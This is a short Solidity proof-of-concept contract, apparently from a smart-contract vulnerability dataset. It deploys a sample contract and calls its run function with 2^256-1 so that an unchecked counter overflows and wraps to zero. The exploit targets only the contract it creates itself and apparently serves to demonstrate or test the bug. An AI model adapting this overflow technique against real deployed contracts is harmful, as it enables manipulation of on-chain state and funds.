pragma solidity ^0.4.24;

import "../dataset/arithmetic/integer_overflow_add.sol";

contract IntegerOverflowAddAttack {
    IntegerOverflowAdd public victim;

    constructor() public {
        victim = new IntegerOverflowAdd();
    }

    // Trigger the overflow: count starts at 1, adding (2^256 - 1) wraps it to 0.
    function attack() public {
        uint256 maxUint = uint256(0) - 1; // 2^256 - 1
        victim.run(maxUint);
    }

    function victimCount() public view returns (uint256) {
        return victim.count();
    }
}
